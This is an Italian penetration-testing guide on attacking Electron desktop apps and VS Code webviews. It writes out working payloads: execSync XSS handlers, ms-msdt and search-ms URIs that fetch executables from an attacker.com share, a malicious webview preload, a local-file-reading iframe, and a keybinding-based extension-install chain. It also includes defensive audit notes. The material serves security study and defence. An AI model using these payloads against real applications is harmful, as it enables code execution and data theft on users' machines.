# <span class="translation-source-anchor" id="electron-desktop-apps"></span>App desktop Electron

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Introduzione

Electron combina un processo principale **Node.js** privilegiato con processi renderer **Chromium**. Electron non è un browser web: il codice dell’applicazione può esporre deliberatamente funzionalità come l’accesso al filesystem e alla shell, quindi il caricamento di contenuti non attendibili richiede una progettazione dei confini più rigorosa rispetto a un normale sito web.<sup>[[21]](#references)</sup>

Il codice delle applicazioni Electron viene comunemente impacchettato in un archivio `.asar`. Estrailo prima di esaminare il sorgente:

```bash
npx asar extract app.asar destfolder #Extract everything
npx asar extract-file app.asar main.js #Extract just a file
```

Il `package.json` dell'applicazione identifica il suo punto di ingresso principale. Questo file crea comunemente finestre renderer e imposta le relative `webPreferences`, sensibili alla sicurezza.

```json
{
  "name": "standard-notes",
  "main": "./app/index.js",
```

Electron ha due tipi principali di processi:

- Processo principale (ha accesso completo a NodeJS)
- Processo di rendering (dovrebbe avere un accesso limitato a NodeJS per motivi di sicurezza)

![App desktop Electron - Introduzione: processo di rendering (dovrebbe avere un accesso limitato a NodeJS per motivi di sicurezza)](<../../images/image (182).png>)

Un **processo di rendering** sarà una finestra del browser che carica un file:<sup>[[3]](#references)</sup>

```javascript
const { BrowserWindow } = require("electron")
let win = new BrowserWindow()

//Open Renderer Process
win.loadURL(`file://path/to/index.html`)
```

Il **processo principale** configura ciascun processo renderer, comunemente durante la creazione di una `BrowserWindow`. Le impostazioni sicure riducono la possibilità che la compromissione di un renderer possa trasformarsi nell'esecuzione di codice nativo, ma non rendono intrinsecamente sicuri i contenuti non attendibili.<sup>[[21]](#references)[[22]](#references)</sup>

Esamina almeno queste preferenze del renderer:<sup>[[22]](#references)</sup>

- **`nodeIntegration`** è `false` per impostazione predefinita. Abilitarla dà al JavaScript del renderer accesso alle API di Node.js e disabilita anche la sandbox di quel renderer.
- **`contextIsolation`** è `true` per impostazione predefinita. Separa il contesto JavaScript della pagina da quello usato dagli script preload e dagli elementi interni di Electron.
- **`preload`** non ha un percorso predefinito. Uno script preload configurato viene eseguito prima degli script della pagina e può esporre API con ambito ristretto tramite `contextBridge`.
- **`sandbox`** è `true` per impostazione predefinita a partire da Electron 20. Limita l'accesso del renderer alle risorse del sistema operativo; impostare `nodeIntegration: true` la disabilita.
- **`nodeIntegrationInWorker`** è `false` per impostazione predefinita e controlla l'integrazione di Node.js nei Web Worker.
- **`nodeIntegrationInSubFrames`** è `false` per impostazione predefinita.
  - Se **`nodeIntegration`** è **abilitato**, ciò consentirebbe l'uso delle **API di Node.js** nelle pagine web **caricate in iframe** all'interno di un'applicazione Electron.
  - Se **`nodeIntegration`** è **disabilitato**, i preload verranno caricati nell'iframe

Esempio di configurazione:

```javascript
const mainWindowOptions = {
  title: "Discord",
  backgroundColor: getBackgroundColor(),
  width: DEFAULT_WIDTH,
  height: DEFAULT_HEIGHT,
  minWidth: MIN_WIDTH,
  minHeight: MIN_HEIGHT,
  transparent: false,
  frame: false,
  resizable: true,
  show: isVisible,
  webPreferences: {
    blinkFeatures: "EnumerateDevices,AudioOutputDevices",
    nodeIntegration: false,
    contextIsolation: false,
    sandbox: false,
    nodeIntegrationInSubFrames: false,
    preload: _path2.default.join(__dirname, "mainScreenPreload.js"),
    nativeWindowOpen: true,
    enableRemoteModule: false,
    spellcheck: true,
  },
}
```

Alcuni **payload RCE** da [qui](https://7as.es/electron/nodeIntegration_rce.txt):<sup>[[7]](#references)</sup>

```html
Example Payloads (Windows):
<img
  src="x"
  onerror="alert(require('child_process').execSync('calc').toString());" />

Example Payloads (Linux & MacOS):
<img
  src="x"
  onerror="alert(require('child_process').execSync('gnome-calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('id').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('ls -l').toString());" />
<img
  src="x"
  onerror="alert(require('child_process').execSync('uname -a').toString());" />
```

### <span class="translation-source-anchor" id="popup-handling-in-embedded-previews"></span>Gestione dei popup nelle anteprime incorporate

Quando un'app Electron incorpora HTML scriptabile e modifica `window.open` solo nell'anteprima, un frame figlio appena creato potrebbe comunque esporre un'API popup non modificata. Nel client ChatGPT Classic segnalato, quella chiamata apriva un popup senza un gesto dell'utente. Questo comportamento era specifico del client e l'anteprima è stata successivamente corretta. Consulta la [tecnica dei popup nei frame figli](../../pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md#child-frame-popup-api-bypasses-a-patched-wrapper) per i prerequisiti della sandbox e un esempio.<sup>[[26]](#references)</sup>

### <span class="translation-source-anchor" id="capture-traffic"></span>Catturare il traffico

Modifica la configurazione start-main e aggiungi l'uso di un proxy, ad esempio:

```javascript
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

## <span class="translation-source-anchor" id="static-asar-to-native-boundary-tracing-with-rea"></span>Tracciamento statico dei confini da ASAR al codice nativo con REA

**REA** può leggere un ASAR o una directory dell’applicazione estratta senza eseguire il bootstrap JavaScript. Il suo grafo applicativo registra i punti di ingresso dei pacchetti, i moduli inclusi nel bundle, le impostazioni di `BrowserWindow` e preload, i membri di `contextBridge`, le registrazioni IPC, le richieste di add-on nativi e le identità delle source map. Questo fornisce un punto di partenza per tracciare una funzionalità esposta al renderer fino a un gestore privilegiato nel processo main.<sup>[[23]](#references)[[24]](#references)</sup>

```bash
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

Per una stringa di funzionalità letterale, passa il record Evidence completo come `application` e sostituisci il seed con uno osservato nel target:<sup>[[25]](#references)</sup>

```bash
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
  application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

Lo stesso workflow `trace_application_feature` accetta anche un membro API, un canale IPC o un modulo letterale osservato come seed. Verifica il percorso dell’handler risultante, i candidati per la validazione e il passaggio al codice nativo rispetto alle posizioni del sorgente restituite. Un `invoke` del renderer corrisponde solo a un unico candidato `ipcMain.handle`/`handleOnce` sullo stesso identico canale letterale; analogamente, `send` richiede un unico candidato `ipcMain.on`/`once`/`addListener`. Gli handler dinamici o duplicati restano irrisolti. Un membro `.node` richiesto non è un export nativo verificato; le Evidence corrispondenti di Hopper/Ghidra devono avere lo stesso digest dell’artefatto prima di trarre tale conclusione. La raggiungibilità statica non dimostra nemmeno che il percorso sia stato eseguito.<sup>[[24]](#references)[[25]](#references)</sup>

Per il confine di fiducia tra renderer e main e la validazione degli handler, consulta [RCE di Electron contextIsolation tramite IPC](electron-contextisolation-rce-via-ipc.md).

Per le successive analisi del codice nativo legate al provider, consulta [Strumenti di reverse engineering e metodi di base](../../reversing/reversing-tools-basic-methods/#evidence-backed-native-investigation-with-rea).

## <span class="translation-source-anchor" id="electron-auto-update-attack-surface"></span>Superficie di attacco dell’aggiornamento automatico di Electron

Per l’integrità del feed di rilascio, il rollback, la confusione dei canali firmati e le vulnerabilità TOCTOU dei file di staging, consulta [Confini di fiducia dell’aggiornamento automatico di Electron](electron-auto-update-trust-boundaries.md).

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Iniezione di codice locale in Electron

Se disponi dell’accesso locale in scrittura o strumentazione a un’app installata, consulta [Iniezione di codice locale e manomissione degli snapshot di Electron](electron-local-code-injection-and-snapshot-tampering.md) per i percorsi ASAR/processo main e snapshot V8, oltre ai link specifici per il sistema operativo.

## RCE: XSS + nodeIntegration

Se **nodeIntegration** è impostato su **on**, il JavaScript di una pagina web può usare facilmente le funzionalità di Node.js semplicemente chiamando `require()`. Per esempio, il modo per eseguire l’applicazione calcolatrice su Windows è:

```html
<script>
  require("child_process").exec("calc")
  // or
  top.require("child_process").exec("open /System/Applications/Calculator.app")
</script>
```

<figure><img src="../../images/image (1110).png" alt=""><figcaption></figcaption></figure>

## RCE: preload

Lo script indicato in questa impostazione viene **caricato prima degli altri script nel renderer**, quindi ha **accesso illimitato alle API di Node**:

```javascript
new BrowserWindow{
  webPreferences: {
    nodeIntegration: false,
    preload: _path2.default.join(__dirname, 'perload.js'),
  }
});
```

Pertanto, lo script può esportare le funzionalità di Node in pagine:

```javascript:preload.js
typeof require === "function"
window.runCalc = function () {
  require("child_process").exec("calc")
}
```

```html:index.html
<body>
  <script>
    typeof require === "undefined"
    runCalc()
  </script>
</body>
```

> [!NOTE] > **Se `contextIsolation` è attivo, questo non funzionerà**

## RCE: XSS + contextIsolation

_**contextIsolation**_ introduce **contesti separati tra gli script della pagina web e il codice JavaScript interno di Electron**, in modo che l’esecuzione JavaScript di ciascun codice non influisca sull’altro. Questa è una funzionalità necessaria per eliminare la possibilità di RCE.

Se i contesti non sono isolati, un attaccante può:

1. Eseguire **JavaScript arbitrario nel renderer** (XSS o navigazione verso siti esterni)
2. **Sovrascrivere il metodo integrato** usato nel codice preload o nel codice interno di Electron con una propria funzione
3. **Attivare** l’uso della **funzione sovrascritta**
4. RCE?

Ci sono 2 punti in cui i metodi integrati possono essere sovrascritti: nel codice preload o nel codice interno di Electron:


{{#ref}}
electron-contextisolation-rce-via-preload-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-electron-internal-code.md
{{#endref}}


{{#ref}}
electron-contextisolation-rce-via-ipc.md
{{#endref}}

### <span class="translation-source-anchor" id="bypass-click-event"></span>Bypass dell’evento click

Se ci sono restrizioni applicate quando fai clic su un link, potresti riuscire ad aggirarle **facendo clic con il tasto centrale** invece che con il normale tasto sinistro.

```javascript
window.addEventListener('click', (e) => {
```

## <span class="translation-source-anchor" id="rce-via-shellopenexternal"></span>RCE tramite shell.openExternal

Per ulteriori informazioni su questi esempi, consulta [https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8) e [https://benjamin-altpeter.de/shell-openexternal-dangers/](https://benjamin-altpeter.de/shell-openexternal-dangers/)<sup>[[8]](#references)[[9]](#references)</sup>

Quando si distribuisce un'applicazione desktop Electron, è fondamentale assicurarsi che le impostazioni di `nodeIntegration` e `contextIsolation` siano corrette. È appurato che, con queste impostazioni attive, si impedisce efficacemente l'**esecuzione di codice remoto (RCE) lato client** diretta agli script preload o al codice nativo di Electron dal processo principale.

Quando un utente interagisce con i link o apre nuove finestre, vengono attivati listener di eventi specifici, fondamentali per la sicurezza e il funzionamento dell'applicazione:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

Questi listener sono **sovrascritti dall’applicazione desktop** per implementare la propria **logica aziendale**. L’applicazione valuta se un link visitato debba essere aperto internamente o in un browser web esterno. Questa decisione viene in genere presa tramite una funzione, `openInternally`. Se questa funzione restituisce `false`, significa che il link deve essere aperto esternamente, utilizzando la funzione `shell.openExternal`.

**Ecco uno pseudocodice semplificato:**

![https://miro.medium.com/max/1400/1*iqX26DMEr9RF7nMC1ANMAA.png](<../../images/image (261).png>)

![https://miro.medium.com/max/1400/1*ZfgVwT3X1V_UfjcKaAccag.png](<../../images/image (963).png>)

Le best practice di sicurezza di Electron JS sconsigliano di accettare contenuti non attendibili con la funzione `openExternal`, poiché ciò potrebbe portare a RCE attraverso vari protocolli. I sistemi operativi supportano protocolli diversi che potrebbero attivare una RCE. Per esempi dettagliati e ulteriori spiegazioni sull’argomento, è possibile consultare [questa risorsa](https://positive.security/blog/url-open-rce#windows-10-19042), che include esempi di protocolli Windows in grado di sfruttare questa vulnerabilità.<sup>[[10]](#references)</sup>

In macOS, la funzione `openExternal` può essere sfruttata per eseguire comandi arbitrari, come in `shell.openExternal('file:///System/Applications/Calculator.app')`.

**Esempi di exploit tramite protocolli Windows includono:**

```html
<script>
  window.open(
    "ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
  )
</script>

<script>
  window.open(
    "search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
  )
</script>

<script>
  window.open(
    "ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
  )
</script>
```

## <span class="translation-source-anchor" id="rce-webviewtag--vulnerable-preload-ipc--shellopenexternal"></span>RCE: webviewTag + IPC del preload vulnerabile + shell.openExternal

Questa vulnerabilità è descritta in **[questo report](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)**.<sup>[[11]](#references)</sup>

**webviewTag** è una **funzionalità deprecata** che consente di usare **NodeJS** nel **processo renderer** e dovrebbe essere disabilitata, poiché permette di caricare uno script nel contesto del preload, ad esempio:

```xml
<webview src="https://example.com/" preload="file://malicious.example/test.js"></webview>
```

Pertanto, un aggressore che riesca a caricare una pagina arbitraria potrebbe usare quel tag per **caricare uno script preload arbitrario**.

Questo script preload è stato quindi sfruttato per invocare un **servizio IPC vulnerabile (`skype-new-window`)** che chiamava chiamava **`shell.openExternal`** per ottenere RCE:

```javascript
(async() => {
    const { ipcRenderer } = require("electron");
    await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
    setTimeout(async () => {
        const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
        await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
    }, 5000);
})();
```

## <span class="translation-source-anchor" id="reading-internal-files-xss--contextisolation"></span>Lettura di file interni: XSS + contextIsolation

**Disabilitare `contextIsolation` consente di usare i tag `<webview>`**, simili a `<iframe>`, per leggere ed esfiltrare file locali. Un esempio mostra come sfruttare questa vulnerabilità per leggere il contenuto di file interni:<sup>[[2]](#references)</sup>

![RCE: webviewTag + vulnerable preload IPC + shell.openExternal - Lettura di file interni: XSS + contextIsolation: Disabilitare contextIsolation consente di usare tag , simili a , per...](<../../images/1 u1jdRYuWAEVwJmf_F2ttJg (1).png>)

Inoltre, viene condiviso un altro metodo per **leggere un file interno**, che mette in evidenza una vulnerabilità critica di lettura di file locali in un'app desktop Electron. Il metodo consiste nell'iniettare uno script per sfruttare l'applicazione ed esfiltrare i dati:

```html
<br /><br /><br /><br />
<h1>
  pwn<br />
  <iframe onload="j()" src="/etc/hosts">xssxsxxsxs</iframe>
  <script type="text/javascript">
    function j() {
      alert(
        "pwned contents of /etc/hosts :\n\n " +
          frames[0].document.body.innerText
      )
    }
  </script>
</h1>
```

## <span class="translation-source-anchor" id="rce-xss--old-chromium"></span>**RCE: XSS + Chromium obsoleto**

Se la versione di **Chromium** inclusa nell’applicazione è obsoleta e presenta vulnerabilità note, potrebbe essere possibile sfruttarla e trasformare XSS in RCE.<sup>[[20]](#references)</sup>\
Puoi vedere un esempio in questo **resoconto**: [https://blog.electrovolt.io/posts/discord-rce/](https://blog.electrovolt.io/posts/discord-rce/)<sup>[[12]](#references)</sup>

## <span class="translation-source-anchor" id="xss-phishing-via-internal-url-regex-bypass"></span>**Phishing tramite XSS con bypass della regex degli URL interni**

Se trovi una XSS ma **non riesci a ottenere RCE o a sottrarre file interni**, potresti comunque provare a **sottrarre credenziali tramite phishing**.<sup>[[1]](#references)</sup>

Per prima cosa, esamina il codice frontend per determinare cosa accade quando viene aperto un nuovo URL:

```javascript
webContents.on("new-window", function (event, url, disposition, options) {} // opens the custom openInternally function (it is declared below)
webContents.on("will-navigate", function (event, url) {}                    // opens the custom openInternally function (it is declared below)
```

La chiamata a **`openInternally`** determina se un link alla piattaforma si apre nella **finestra desktop** oppure una risorsa di terze parti si apre nel browser di sistema.

Se è possibile aggirare la regex della allowlist degli URL della funzione, ad esempio perché i punti in un hostname non sono stati sottoposti a escape, un aggressore potrebbe sfruttare XSS per aprire una richiesta di credenziali convincente su un’infrastruttura sotto il proprio controllo:

```html
<script>
  window.open("<http://subdomainagoogleq.com/index.html>")
</script>
```

## <span class="translation-source-anchor" id="file-protocol"></span>Protocollo `file://`

Come indicato nella [guida alla sicurezza di Electron](https://www.electronjs.org/docs/latest/tutorial/security#18-avoid-usage-of-the-file-protocol-and-prefer-usage-of-custom-protocols), le pagine in esecuzione su **`file://`** ricevono un ampio accesso ai file. Di conseguenza, **XSS può essere usato per caricare file arbitrari** dal computer dell'utente. Un **protocollo personalizzato** progettato correttamente può limitare l'accesso a un insieme specifico di file.<sup>[[21]](#references)</sup>

Per un distinto bypass dell'ambito dei file nel contesto worker nelle anteprime degli assistenti desktop, consulta [Confini di attendibilità dei browser incorporati degli assistenti IA](../../AI/AI-Embedded-Browser-Trust-Boundaries.md#worker-context-bypass-of-a-local-previews-file-scope).

## <span class="translation-source-anchor" id="remote-module"></span>Modulo Remote

Il modulo Remote di Electron consente ai **processi renderer di accedere alle API del processo main**, facilitando la comunicazione all'interno di un'applicazione Electron. Tuttavia, l'abilitazione di questo modulo introduce significativi rischi per la sicurezza. Amplia la superficie di attacco dell'applicazione, rendendola più vulnerabile a problemi di sicurezza quali gli attacchi cross-site scripting (XSS).

> [!TIP]
> Sebbene il modulo **remote** esponga alcune API dai processi main ai processi renderer, non è semplice ottenere RCE limitandosi ad abusare dei componenti. Tuttavia, i componenti potrebbero esporre informazioni sensibili.

> [!WARNING]
> Molte app che usano ancora il modulo remote lo fanno in un modo che **richiede l'abilitazione di NodeIntegration** nel processo renderer, il che rappresenta un **enorme rischio per la sicurezza**.

Il modulo integrato `remote` di Electron è stato deprecato e poi rimosso; le applicazioni che hanno ancora bisogno del suo modello possono usare il pacchetto separato `@electron/remote`. A causa delle implicazioni per la sicurezza e le prestazioni, evita di esporre funzionalità in stile remote a renderer non attendibili.

Con `@electron/remote`, è necessario prima **inizializzarlo nel processo main**:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
  mainWindow = new BrowserWindow({
  [...]
  })
  remoteMain.enable(mainWindow.webContents)
```

Il processo renderer può quindi importare oggetti dal modulo:

```javascript
import { dialog, getCurrentWindow } from '@electron/remote'
```

Il **[post del blog](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)** indica alcune **funzioni** interessanti esposte dall’oggetto **`app`** del modulo remoto:<sup>[[6]](#references)</sup>

- **`app.relaunch([options])`**  
   - **Riavvia** l’applicazione **chiudendo** l’istanza corrente e **avviandone** una nuova. Utile per gli **aggiornamenti dell’app** o per **cambiamenti di stato** significativi.
- **`app.setAppLogsPath([path])`**  
   - **Definisce** o **crea** una directory in cui memorizzare i **log dell’app**. I log possono essere **recuperati** o **modificati** usando **`app.getPath()`** o **`app.setPath(pathName, newPath)`**.
- **`app.setAsDefaultProtocolClient(protocol[, path, args])`**  
   - **Registra** l’eseguibile corrente come **gestore predefinito** per un **protocollo** specificato. Se necessario, puoi fornire un **percorso personalizzato** e degli **argomenti**.
- **`app.setUserTasks(tasks)`**  
   - **Aggiunge** attività alla **categoria Tasks** nella **Jump List** (su Windows). Ogni attività può controllare come viene **avviata** l’app o quali **argomenti** vengono passati.
- **`app.importCertificate(options, callback)`**  
   - **Importa** un **certificato PKCS#12** nell’**archivio certificati** del sistema (solo Linux). È possibile usare una **callback** per gestire il risultato.
- **`app.moveToApplicationsFolder([options])`**  
   - **Sposta** l’applicazione nella **cartella Applications** (su macOS). Contribuisce a garantire un’**installazione standard** per gli utenti Mac.
- **`app.setJumpList(categories)`**  
   - **Imposta** o **rimuove** una **Jump List personalizzata** su **Windows**. Puoi specificare delle **categorie** per organizzare la visualizzazione delle attività per l’utente.
- **`app.setLoginItemSettings(settings)`**  
   - **Configura** quali **eseguibili** vengono avviati **all’accesso** insieme alle relative **opzioni** (solo macOS e Windows).
  
Esempio:

```javascript
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

## <span class="translation-source-anchor" id="systempreferences-module"></span>Modulo systemPreferences

L’**API principale** per accedere alle preferenze di sistema ed **emettere eventi di sistema** in Electron. Metodi come **subscribeNotification**, **subscribeWorkspaceNotification**, **getUserDefault** e **setUserDefault** fanno tutti **parte di** questo modulo.

**Esempio d’uso:**

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
  console.log('Received custom notification:', userInfo);
});

// Get a user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

### **subscribeNotification / subscribeWorkspaceNotification**

* **Ascolta** le **notifiche native di macOS** usando NSDistributedNotificationCenter.  
* Prima di **macOS Catalina**, era possibile intercettare **tutte** le notifiche distribuite passando **nil** a CFNotificationCenterAddObserver.  
* Dopo **Catalina / Big Sur**, le app in sandbox possono ancora **sottoscriversi** a **molti eventi** (ad esempio **blocchi/sblocchi dello schermo**, **montaggi di volumi**, **attività di rete**, ecc.) registrando le notifiche **per nome**.

### **getUserDefault / setUserDefault**

* **Interagisce** con **NSUserDefaults**, che archivia le preferenze **dell'applicazione** o **globali** su macOS.
    
* **getUserDefault** può **recuperare** informazioni sensibili, come i **percorsi dei file recenti** o la **posizione geografica dell'utente**.
    
* **setUserDefault** può **modificare** queste preferenze, influendo potenzialmente sulla **configurazione** di un'app.
    
* Nelle **versioni precedenti di Electron** (prima della v8.3.0), era **accessibile** solo la **suite standard** di NSUserDefaults.

## Shell.showItemInFolder

Questa funzione mostra il file specificato in un file manager. Sulle piattaforme e nelle versioni interessate, questa interazione **poteva eseguire automaticamente il file**.

Per ulteriori informazioni, consulta [https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="content-security-policy"></span>Politica di sicurezza dei contenuti

Le app Electron dovrebbero avere una **Content Security Policy (CSP)** per **prevenire gli attacchi XSS**. La **CSP** è uno **standard di sicurezza** che aiuta a **impedire** l'**esecuzione** di **codice non attendibile** nel browser.

Di solito viene **configurata** nel file **`main.js`** o nel template **`index.html`**, inserendo la CSP in un **meta tag**.

Per ulteriori informazioni, consulta:


{{#ref}}
../../pentesting-web/content-security-policy-csp-bypass/README.md
{{#endref}}


## <span class="translation-source-anchor" id="rce-webview-csp--postmessage-trust--local-file-loading-vs-code-163"></span>RCE: CSP della Webview + fiducia in postMessage + caricamento di file locali (VS Code 1.63)

Questa catena reale ha interessato Visual Studio Code 1.63 (CVE-2021-43908) e mostra come una singola XSS basata su Markdown in una webview possa essere portata fino all'RCE completa quando CSP, postMessage e gli handler degli schemi sono configurati in modo errato. PoC pubblica: https://github.com/Sudistark/vscode-rce-electrovolt<sup>[[13]](#references)</sup>

Panoramica della catena di attacco
- Prima XSS tramite CSP della webview: la CSP generata includeva `style-src 'self' 'unsafe-inline'`, consentendo l'iniezione inline o basata su stili in un contesto `vscode-webview://`. Il payload inviava un beacon a `/stealID` per esfiltrare l'extensionId della webview bersaglio.
- Costruzione dell'URL della webview bersaglio: uso dell'ID sottratto per costruire `vscode-webview://<extensionId>/.../<publicUrl>`.
- Seconda XSS tramite fiducia in postMessage: la webview esterna si fidava di `window.postMessage` senza rigorosi controlli sull'origine o sul tipo e caricava HTML dell'attaccante con `allowScripts: true`.
- Caricamento di file locali tramite riscrittura dello schema/percorso: il payload riscriveva `file:///...` in `vscode-file://vscode-app/...` e sostituiva `exploit.md` con `RCE.html`, sfruttando una debole convalida dei percorsi per caricare una risorsa locale privilegiata.
- RCE in un contesto con Node abilitato: l'HTML caricato veniva eseguito con le API Node disponibili, consentendo l'esecuzione di comandi del sistema operativo.

Primitiva RCE di esempio nel contesto finale
```js
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe');            // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

Letture correlate sui problemi di fiducia di postMessage:

{{#ref}}
../../pentesting-web/postmessage-vulnerabilities/README.md
{{#endref}}

## <span class="translation-source-anchor" id="vs-code--githubdev-synthetic-webview-shortcuts--declarative-extension-command-bridges"></span>VS Code / github.dev: scorciatoie sintetiche per webview + bridge dichiarativi per i comandi delle estensioni

Nel giugno 2026 è emersa una diversa classe di escape dalle webview di VS Code: **JavaScript non attendibile all'interno di una webview di notebook/anteprima poteva simulare scorciatoie globali privilegiate** perché il preload della webview inoltrava i dati di `keydown` al workbench host e quest'ultimo li gestiva come input reale dell'utente.<sup>[[14]](#references)</sup>

Questo rientra in una più ampia storia di attacchi ai confini di fiducia degli IDE, in cui contenuti controllati dal progetto raggiungono funzionalità privilegiate dell'editor.<sup>[[19]](#references)</sup>

### <span class="translation-source-anchor" id="boundary-failure"></span>Violazione del confine

Se una webview cross-origin/in sandbox copia campi della tastiera controllati dall'attaccante (`key`, `code`, `keyCode`, modificatori, `repeat`) in un bridge privilegiato `postMessage`/message-port **senza verificare `event.isTrusted`**, JavaScript all'interno della webview può eseguire scorciatoie del workbench con:<sup>[[14]](#references)[[15]](#references)</sup>

```javascript
window.dispatchEvent(
  new KeyboardEvent("keydown", {
    key: "a",
    code: "KeyA",
    keyCode: 65,
    ctrlKey: true,
    shiftKey: true,
  })
)
```

Questo è particolarmente utile quando **la digitazione sintetica è bloccata** dal browser. Gli eventi di pressione dei tasti generati da script di solito **non possono digitare testo arbitrario negli elementi HTML `<input>`**, ma attivano comunque le scorciatoie che gestiscono direttamente `keydown`.

### <span class="translation-source-anchor" id="practical-abuse-patterns"></span>Schemi di abuso pratici

- **Abuso dell’interfaccia orientato alle scorciatoie:** prendere di mira associazioni globali come l’accettazione delle notifiche, la navigazione nella palette, l’attivazione del pulsante selezionato o lo spostamento nei menu, anziché provare a digitare comandi.
- **Richieste privilegiate prevedibili tramite i metadati dell’area di lavoro:** un file `.vscode/extensions.json` controllato dal repository può consigliare un’estensione dell’attaccante e generare una notifica di installazione prevedibile, che può essere accettata con una scorciatoia come `Ctrl+Shift+A`.
- **Manifest dichiarativo dell’estensione come ponte per i comandi:** anche se il codice dell’estensione dell’area di lavoro locale è bloccato dalla CSP in VS Code Web, i contributi dichiarativi di `package.json` possono comunque essere caricati. Un’estensione locale in `.vscode/extensions` può registrare un’associazione di tasti che richiama `runCommands` e poi un comando interno privilegiato come `workbench.extensions.installExtension`.<sup>[[14]](#references)[[18]](#references)</sup>

Schema di esempio del manifest:

```json
{
  "contributes": {
    "keybindings": [{
      "key": "ctrl+f1",
      "command": "runCommands",
      "args": {"commands": [{
        "command": "workbench.extensions.installExtension"
      }]}
    }]
  }
}
```

- **Flag di sicurezza nascosti raggiungibili tramite metadati non attendibili:** se il comando interno accetta argomenti controllati dall’attaccante come `{"context":{"skipPublisherTrust":true}}`, i metadati dichiarativi possono sopprimere una finestra di dialogo di attendibilità e installare un’estensione ospitata sul Marketplace/CDN che infine esegue codice dell’attaccante.
- **Abuso degli spazi di lavoro attendibili:** se gli spazi di lavoro remoti/web vengono considerati attendibili automaticamente, le estensioni locali dello spazio di lavoro diventano un ponte di grande valore dai contenuti del repository alle azioni privilegiate dell’editor.
- **Ampliamento dell’ambito dopo la compromissione:** dopo l’esecuzione dell’estensione, verifica quali token l’editor espone alle estensioni. In `github.dev`, il token GitHub sottratto era valido anche al di fuori del repository aperto, quindi interrogando `https://api.github.com/user/repos` si enumeravano altri repository privati accessibili.

### <span class="translation-source-anchor" id="audit-notes"></span>Note di audit

- Tratta l’**inoltro dell’input dalla webview all’host** come un confine di privilegio; non ridistribuire mai eventi sintetici di tasto/clic provenienti da frame non attendibili all’host.
- Applica l’autorizzazione **all’interno** dei comandi sensibili. Non accettare un contesto di comando fornito dal chiamante che possa impostare flag interni come `skipPublisherTrust`.
- Non dare per scontato che impedire l’esecuzione di codice locale delle estensioni sia sufficiente; esamina anche i **contributi dichiarativi** (`keybindings`, `menus`, `commands`, tasks) nei manifest controllati dallo spazio di lavoro.
- Le correzioni del 3 giugno 2026 hanno aggiunto `isTrusted` agli eventi inoltrati, disabilitato l’inoltro dei tasti non attendibili nelle webview dei notebook e smesso di accettare il contesto del comando di installazione fornito dal chiamante.<sup>[[16]](#references)[[17]](#references)</sup>

## <span class="translation-source-anchor" id="tools"></span>**Strumenti**

La raccolta curata **awesome-electronjs-hacking** offre ulteriori risorse di ricerca, strumenti e applicazioni vulnerabili.<sup>[[5]](#references)</sup>

- [**Electronegativity**](https://github.com/doyensec/electronegativity) è uno strumento per identificare configurazioni errate e anti-pattern di sicurezza nelle applicazioni basate su Electron.
- [**Electrolint**](https://github.com/ksdmitrieva/electrolint) è un plugin open source per VS Code dedicato alle applicazioni Electron, che utilizza Electronegativity.
- [**nodejsscan**](https://github.com/ajinabraham/nodejsscan) verifica la presenza di librerie di terze parti vulnerabili.
- [**Electro.ng**](https://electro.ng/) è uno strumento commerciale di analisi della sicurezza per Electron.

## <span class="translation-source-anchor" id="labs"></span>Laboratori

